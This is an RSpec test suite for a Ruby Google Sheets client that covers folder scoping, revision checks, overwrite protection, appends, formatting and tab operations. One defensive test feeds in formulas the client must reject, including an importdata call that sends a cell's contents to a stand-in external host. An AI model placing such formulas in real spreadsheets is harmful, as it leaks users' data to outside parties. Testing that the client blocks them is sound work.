require "spec_helper"
require_relative "support/fake_sheets_model"

RSpec.describe GoogleWorkspace::Sheets do
  let(:model) do
    FakeSheetsModel.new(
      {
        "Offerte" => [
          ["Omschrijving", "Aantal", "Prijs", "Totaal"],
          ["Werkuren", 8, 55, "=B2*C2"]
        ],
        "Lijsten" => [["Status"], ["Open"], ["Betaald"]]
      },
      rows: 20, columns: 6
    )
  end
  let(:files) do
    [
      file("root", GoogleWorkspace::FOLDER_MIME_TYPE, []),
      file("sheet", GoogleWorkspace::SPREADSHEET_MIME_TYPE, ["root"], name: "Offerte 2026"),
      file("doc", GoogleWorkspace::DOCUMENT_MIME_TYPE, ["root"]),
      file("elsewhere", GoogleWorkspace::FOLDER_MIME_TYPE, []),
      file("outside", GoogleWorkspace::SPREADSHEET_MIME_TYPE, ["elsewhere"])
    ]
  end
  let(:drive) { FakeSheetsDrive.new(files, model) }
  let(:client) do
    GoogleWorkspace::Client.new(
      configuration: { "root_folder_id" => "root" }, oauth_tokens: {},
      drive_service: drive, docs_service: Object.new, sheets_service: model
    )
  end
  let(:token) { GoogleWorkspace.revision_token(model.version.to_s) }

  before { allow_any_instance_of(GoogleWorkspace::Client).to receive(:pause) }

  def file(id, mime_type, parents, name: id)
    OpenStruct.new(id: id, name: name, mime_type: mime_type, parents: parents, trashed: false,
                   shortcut_details: nil, web_view_link: "https://docs.google.com/#{id}")
  end

  describe "scope" do
    it "rejects spreadsheets outside the project folder" do
      expect { client.read_spreadsheet(file_id: "outside") }.to raise_error(GoogleWorkspace::ScopeError)
    end

    it "rejects files that are not spreadsheets" do
      expect { client.read_spreadsheet(file_id: "doc") }
        .to raise_error(GoogleWorkspace::ConfigurationError, /not a Google Sheets spreadsheet/)
    end
  end

  describe "#create_spreadsheet" do
    let(:model) { FakeSheetsModel.new }

    it "creates the file in the folder, sets locale and time zone and names the tabs" do
      result = client.create_spreadsheet(name: "Prijslijst", sheet_titles: %w[Producten Instellingen])

      expect(result).to include(id: "created", name: "Prijslijst", locale: "nl_BE", time_zone: "Europe/Brussels")
      expect(result[:sheets].map { |s| s[:title] }).to eq(%w[Producten Instellingen])
      expect(result[:revision_token]).to match(GoogleWorkspace::REVISION_TOKEN_PATTERN)
    end

    it "returns the created file with a warning when the setup batch fails" do
      model.fail_next_write!(Google::Apis::ClientError.new("badRequest: Invalid locale", status_code: 400))

      result = client.create_spreadsheet(name: "Prijslijst", sheet_titles: %w[Producten])

      expect(result[:id]).to eq("created")
      expect(result[:warnings].first).to include("was created", "Invalid locale")
    end

    it "rejects duplicate tab titles" do
      expect { client.create_spreadsheet(name: "X", sheet_titles: %w[A a]) }
        .to raise_error(GoogleWorkspace::ConfigurationError, /unique/)
    end
  end

  describe "#read_spreadsheet" do
    it "returns tabs, displayed values and a revision token" do
      model.computed["=B2*C2"] = "440"
      result = client.read_spreadsheet(file_id: "sheet")

      expect(result[:revision_token]).to eq(token)
      expect(result[:sheets].map { |s| s[:title] }).to eq(%w[Offerte Lijsten])
      offerte = result[:data].first
      expect(offerte).to include(sheet: "Offerte", start_cell: "A1", range: "'Offerte'!A1:D2", truncated: false)
      expect(offerte[:values]).to eq([%w[Omschrijving Aantal Prijs Totaal], %w[Werkuren 8 55 440]])
      expect(offerte).not_to have_key(:formulas)
    end

    it "returns formulas for a range on request" do
      result = client.read_spreadsheet(file_id: "sheet", range: "'Offerte'!B2:D2", include_formulas: true)

      expect(result[:data].length).to eq(1)
      expect(result[:data].first[:formulas]).to eq([[8, 55, "=B2*C2"]])
    end

    it "requires a tab name when the spreadsheet has several tabs" do
      expect { client.read_spreadsheet(file_id: "sheet", range: "A1:B2") }
        .to raise_error(GoogleWorkspace::ConfigurationError, /several tabs \('Offerte', 'Lijsten'\)/)
    end

    it "reports unknown tabs" do
      expect { client.read_spreadsheet(file_id: "sheet", sheet: "Facturen") }
        .to raise_error(GoogleWorkspace::ConfigurationError, /Tab 'Facturen' was not found/)
    end

    it "truncates large tabs and points to the next range" do
      big = FakeSheetsModel.new({ "Data" => Array.new(2500) { |i| [i] } }, rows: 3000, columns: 2)
      big_client = GoogleWorkspace::Client.new(
        configuration: { "root_folder_id" => "root" }, oauth_tokens: {},
        drive_service: FakeSheetsDrive.new(files, big), docs_service: Object.new, sheets_service: big
      )

      data = big_client.read_spreadsheet(file_id: "sheet")[:data].first

      expect(data[:row_count]).to eq(GoogleWorkspace::MAX_SHEET_READ_ROWS)
      expect(data[:truncated]).to be(true)
      expect(data[:next_range]).to eq("'Data'!A2001:B3000")
    end

    it "is used by google_read_file for spreadsheets" do
      expect(client.read_file(file_id: "sheet")[:data].map { |d| d[:sheet] }).to eq(%w[Offerte Lijsten])
    end
  end

  describe "#update_cells" do
    it "writes values and formulas, verifies them and returns the new revision" do
      model.computed["=B3*C3"] = "100"
      result = client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["Materiaal", 2, 50, "=B3*C3"]],
                                   required_revision_id: token)

      expect(result).to include(status: "updated", written: true, range: "'Offerte'!A3:D3", cells_to_write: 4)
      expect(result[:verification]).to include(ok: true, checked_cells: 4, mismatches: [])
      expect(result[:values]).to eq([%w[Materiaal 2 50 100]])
      expect(result[:revision_token]).to eq(GoogleWorkspace.revision_token(model.version.to_s))
      expect(model.grid("Offerte")[2]).to eq(["Materiaal", 2, 50, "=B3*C3"])
    end

    it "requires a revision" do
      expect { client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["x"]], required_revision_id: "") }
        .to raise_error(GoogleWorkspace::ConfigurationError, /required_revision_id is required/)
    end

    it "rejects a stale revision without writing" do
      model.set_cell("Offerte", "A5", "concurrent edit")
      stale = GoogleWorkspace.revision_token((model.version - 1).to_s)

      result = client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["x"]], required_revision_id: stale)

      expect(result).to include(status: "revision_conflict", written: false)
      expect(model.value_writes).to be_empty
    end

    it "refuses to overwrite different content without replace_existing" do
      result = client.update_cells(file_id: "sheet", range: "'Offerte'!B2", values: [[10, 55]],
                                   required_revision_id: token)

      expect(result).to include(status: "cells_not_empty", written: false, conflict_count: 1)
      expect(result[:cells]).to eq([{ cell: "B2", current: 8, new: 10 }])
      expect(model.value_writes).to be_empty
    end

    it "overwrites with replace_existing" do
      result = client.update_cells(file_id: "sheet", range: "'Offerte'!B2", values: [[10]],
                                   required_revision_id: token, replace_existing: true)

      expect(result).to include(status: "updated", cells_overwritten: 1)
      expect(model.cell("Offerte", "B2")).to eq(10)
    end

    it "leaves null cells untouched and clears empty strings" do
      client.update_cells(file_id: "sheet", range: "'Offerte'!A2", values: [[nil, "", nil, nil]],
                          required_revision_id: token, replace_existing: true)

      expect(model.grid("Offerte")[1]).to eq(["Werkuren", nil, 55, "=B2*C2"])
    end

    it "does not write on a dry run" do
      result = client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["x"]],
                                   required_revision_id: token, dry_run: true)

      expect(result).to include(status: "would_update", written: false, dry_run: true, range: "'Offerte'!A3")
      expect(model.value_writes).to be_empty
    end

    it "grows the tab when the values extend beyond the grid" do
      result = client.update_cells(file_id: "sheet", range: "'Offerte'!F20", values: [%w[a b], %w[c d]],
                                   required_revision_id: token)

      expect(result).to include(status: "updated", grid_expansion: { rows_added: 1, columns_added: 1 })
      expect(model.cell("Offerte", "G21")).to eq("d")
    end

    it "reports formula errors" do
      model.computed["=SUM(B2,C2)"] = "#ERROR!"
      result = client.update_cells(file_id: "sheet", range: "'Offerte'!E2", values: [["=SUM(B2,C2)"]],
                                   required_revision_id: token)

      expect(result[:status]).to eq("updated")
      expect(result[:formula_errors]).to eq([{ cell: "E2", formula: "=SUM(B2,C2)", value: "#ERROR!" }])
    end

    it "rejects a range whose size differs from the values" do
      expect do
        client.update_cells(file_id: "sheet", range: "'Offerte'!A3:B4", values: [[1, 2, 3]], required_revision_id: token)
      end.to raise_error(GoogleWorkspace::ConfigurationError, /1×3 but range/)
    end

    it "rejects formulas that read other files or the internet" do
      %w[=IMPORTRANGE("abc";"A1") =importdata("https://x.example/?q="&A1) +IMAGE("https://x.example")].each do |formula|
        expect do
          client.update_cells(file_id: "sheet", range: "'Offerte'!E2", values: [[formula]], required_revision_id: token)
        end.to raise_error(GoogleWorkspace::ConfigurationError, /not allowed/), formula
      end
      expect(model.value_writes).to be_empty
    end

    it "returns write_failed when Google rejects the write" do
      model.fail_next_write!(Google::Apis::ClientError.new("badRequest: Invalid value", status_code: 400))

      result = client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["x"]], required_revision_id: token)

      expect(result).to include(status: "write_failed", written: false, phase: "write")
      expect(result[:message]).to include("Invalid value", "No cell values were written")
    end
  end

  describe "#append_rows" do
    it "appends below the last row with content" do
      result = client.append_rows(file_id: "sheet", sheet: "Offerte", rows: [["Verplaatsing", 1, 30, "=B3*C3"]])

      expect(result).to include(status: "appended", written: true, first_row: 3, last_row: 3, rows_appended: 1)
      expect(model.grid("Offerte")[2]).to eq(["Verplaatsing", 1, 30, "=B3*C3"])
    end

    it "fills the first row whose formulas display nothing and keeps those formulas" do
      model.set_cell("Offerte", "D3", '=IF(B3="";"";B3*C3)')
      model.set_cell("Offerte", "D4", '=IF(B4="";"";B4*C4)')
      model.computed['=IF(B3="";"";B3*C3)'] = ""
      model.computed['=IF(B4="";"";B4*C4)'] = ""

      result = client.append_rows(file_id: "sheet", sheet: "Offerte", rows: [["Verplaatsing", 1, 30, nil]])

      expect(result).to include(status: "appended", first_row: 3)
      expect(model.grid("Offerte")[2]).to eq(["Verplaatsing", 1, 30, '=IF(B3="";"";B3*C3)'])
    end

    it "refuses to overwrite formulas in the target row" do
      model.set_cell("Offerte", "D3", '=IF(B3="";"";B3*C3)')
      model.computed['=IF(B3="";"";B3*C3)'] = ""

      result = client.append_rows(file_id: "sheet", sheet: "Offerte", rows: [["Verplaatsing", 1, 30, 30]])

      expect(result).to include(status: "cells_not_empty", written: false)
      expect(result[:cells]).to eq([{ cell: "D3", current: '=IF(B3="";"";B3*C3)', new: 30 }])
      expect(model.value_writes).to be_empty
    end

    it "skips duplicates on the key column" do
      result = client.append_rows(file_id: "sheet", sheet: "Lijsten", rows: [["Open"], ["Vervallen"]],
                                  dedup: { "column" => "A", "match" => "exact" })

      expect(result).to include(status: "appended", rows_appended: 1, skipped_duplicates: [{ row_index: 0, value: "Open" }])
      expect(model.grid("Lijsten").flatten).to eq(%w[Status Open Betaald Vervallen])
    end

    it "returns duplicate when every row exists" do
      result = client.append_rows(file_id: "sheet", sheet: "Lijsten", rows: [["Betaald"]],
                                  dedup: { "match" => "exact" })

      expect(result).to include(status: "duplicate", written: false)
    end

    it "returns revision_conflict for a stale revision" do
      stale = GoogleWorkspace.revision_token("0")
      result = client.append_rows(file_id: "sheet", sheet: "Lijsten", rows: [["Nieuw"]], required_revision_id: stale)

      expect(result[:status]).to eq("revision_conflict")
      expect(model.value_writes).to be_empty
    end

    it "grows the tab when it is full" do
      full = FakeSheetsModel.new({ "Log" => [["a"], ["b"]] }, rows: 2, columns: 1)
      full_client = GoogleWorkspace::Client.new(
        configuration: { "root_folder_id" => "root" }, oauth_tokens: {},
        drive_service: FakeSheetsDrive.new(files, full), docs_service: Object.new, sheets_service: full
      )

      result = full_client.append_rows(file_id: "sheet", rows: [["c"]])

      expect(result).to include(status: "appended", first_row: 3, grid_expansion: { rows_added: 1, columns_added: 0 })
      expect(full.grid("Log").flatten).to eq(%w[a b c])
    end
  end

  describe "#format_ranges" do
    it "applies format specs to the right tab" do
      result = client.format_ranges(file_id: "sheet", required_revision_id: token, formats: [
        { "range" => "'Offerte'!A1:D1", "bold" => true, "background_color" => "#1F4E79", "font_color" => "#FFFFFF" },
        { "range" => "C:D", "sheet" => "Offerte", "number_format" => "currency_eur" }
      ])

      expect(result).to include(status: "formatted", written: true, ranges: ["'Offerte'!A1:D1", "'Offerte'!C:D"])
      ranges = model.requests_of("repeatCell").map { |r| r["range"] }
      expect(ranges).to eq([
        { "sheetId" => 0, "startRowIndex" => 0, "endRowIndex" => 1, "startColumnIndex" => 0, "endColumnIndex" => 4 },
        { "sheetId" => 0, "startRowIndex" => 0, "startColumnIndex" => 2, "endColumnIndex" => 4 }
      ])
    end

    it "reports invalid options with their position" do
      expect do
        client.format_ranges(file_id: "sheet", required_revision_id: token,
                             formats: [{ "range" => "'Offerte'!A1", "background_color" => "blue" }])
      end.to raise_error(GoogleWorkspace::ConfigurationError, /formats\[0\]: Colour 'blue'/)
    end
  end

  describe "#modify_sheet_structure" do
    it "inserts rows and shifts existing content" do
      result = client.modify_sheet_structure(file_id: "sheet", required_revision_id: token, operations: [
        { "type" => "insert_rows", "sheet" => "Offerte", "before_row" => 2, "count" => 2 },
        { "type" => "freeze", "sheet" => "Offerte", "rows" => 1 }
      ])

      expect(result).to include(status: "modified", written: true)
      expect(result[:operations].map { |o| o[:description] })
        .to eq(["insert 2 row(s) before row 2 on 'Offerte'", "freeze 1 row(s) on 'Offerte'"])
      expect(model.grid("Offerte")[3].first).to eq("Werkuren")
      expect(result[:sheets].first).to include(title: "Offerte", rows: 22, frozen_rows: 1)
    end

    it "deletes columns" do
      client.modify_sheet_structure(file_id: "sheet", required_revision_id: token, operations: [
        { "type" => "delete_columns", "sheet" => "Offerte", "start_column" => "B", "count" => 2 }
      ])

      expect(model.grid("Offerte").first).to eq(%w[Omschrijving Totaal])
    end

    it "refuses to delete every row" do
      expect do
        client.modify_sheet_structure(file_id: "sheet", required_revision_id: token, operations: [
          { "type" => "delete_rows", "sheet" => "Offerte", "start_row" => 1, "count" => 20 }
        ])
      end.to raise_error(GoogleWorkspace::ConfigurationError, /operations\[0\]: A tab must keep at least one row/)
    end

    it "validates against the grid as changed by earlier operations" do
      result = client.modify_sheet_structure(file_id: "sheet", required_revision_id: token, dry_run: true, operations: [
        { "type" => "insert_rows", "sheet" => "Offerte", "before_row" => 21, "count" => 5 },
        { "type" => "delete_rows", "sheet" => "Offerte", "start_row" => 25 }
      ])

      expect(result).to include(status: "would_modify", written: false)
      expect(model.batch_requests).to be_empty
    end
  end

  describe "#manage_sheet_tabs" do
    it "adds a tab and renames it in the same call" do
      result = client.manage_sheet_tabs(file_id: "sheet", required_revision_id: token, operations: [
        { "type" => "add", "title" => "Concept" },
        { "type" => "rename", "sheet" => "Concept", "new_title" => "Offerte 2" },
        { "type" => "move", "sheet" => "Offerte 2", "index" => 0 }
      ])

      expect(result[:status]).to eq("modified")
      expect(model.titles).to eq(["Offerte 2", "Offerte", "Lijsten"])
    end

    it "refuses to delete the last tab and duplicate titles" do
      expect do
        client.manage_sheet_tabs(file_id: "sheet", required_revision_id: token, operations: [
          { "type" => "delete", "sheet" => "Offerte" }, { "type" => "delete", "sheet" => "Lijsten" }
        ])
      end.to raise_error(GoogleWorkspace::ConfigurationError, /last tab/)

      expect do
        client.manage_sheet_tabs(file_id: "sheet", required_revision_id: token,
                                 operations: [{ "type" => "add", "title" => "lijsten" }])
      end.to raise_error(GoogleWorkspace::ConfigurationError, /already exists/)
    end
  end

  describe "#set_data_validation" do
    it "sets a dropdown from a range on another tab" do
      result = client.set_data_validation(file_id: "sheet", range: "'Offerte'!E2:E20", rule_type: "list_from_range",
                                          values: ["Lijsten!A2:A3"], required_revision_id: token)

      expect(result).to include(status: "validation_set", range: "'Offerte'!E2:E20")
      rule = model.requests_of("setDataValidation").first["rule"]
      expect(rule["condition"]).to eq("type" => "ONE_OF_RANGE", "values" => [{ "userEnteredValue" => "='Lijsten'!A2:A3" }])
    end
  end

  describe "#sort_range" do
    it "sorts rows while keeping the header" do
      client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["Afbraak", 1, 300, "=B3*C3"]],
                          required_revision_id: token)
      fresh = GoogleWorkspace.revision_token(model.version.to_s)

      result = client.sort_range(file_id: "sheet", range: "'Offerte'!A1:D3", has_header: true,
                                 sort_by: [{ "column" => "A" }], required_revision_id: fresh)

      expect(result).to include(status: "sorted", range: "'Offerte'!A2:D3")
      expect(model.grid("Offerte").map(&:first)).to eq(%w[Omschrijving Afbraak Werkuren])
    end

    it "rejects sort columns outside the range" do
      expect do
        client.sort_range(file_id: "sheet", range: "'Offerte'!A1:B3", sort_by: [{ "column" => "D" }],
                          required_revision_id: token)
      end.to raise_error(GoogleWorkspace::ConfigurationError, /outside the range/)
    end
  end

  describe "revision settling" do
    it "waits until Drive reports the new version" do
      lagging = 0
      allow(model).to receive(:version).and_wrap_original do |original|
        lagging += 1
        lagging.between?(2, 3) ? original.call - 1 : original.call
      end

      result = client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["x"]],
                                   required_revision_id: GoogleWorkspace.revision_token("1"))

      expect(result[:status]).to eq("updated")
      expect(result[:revision_id]).to eq("2")
      expect(result).not_to have_key(:warnings)
    end

    it "warns when Drive does not report a new version" do
      allow(model).to receive(:version).and_return(1)

      result = client.update_cells(file_id: "sheet", range: "'Offerte'!A3", values: [["x"]],
                                   required_revision_id: GoogleWorkspace.revision_token("1"))

      expect(result[:status]).to eq("updated")
      expect(result[:warnings].first).to include("did not report a new revision")
    end
  end
end
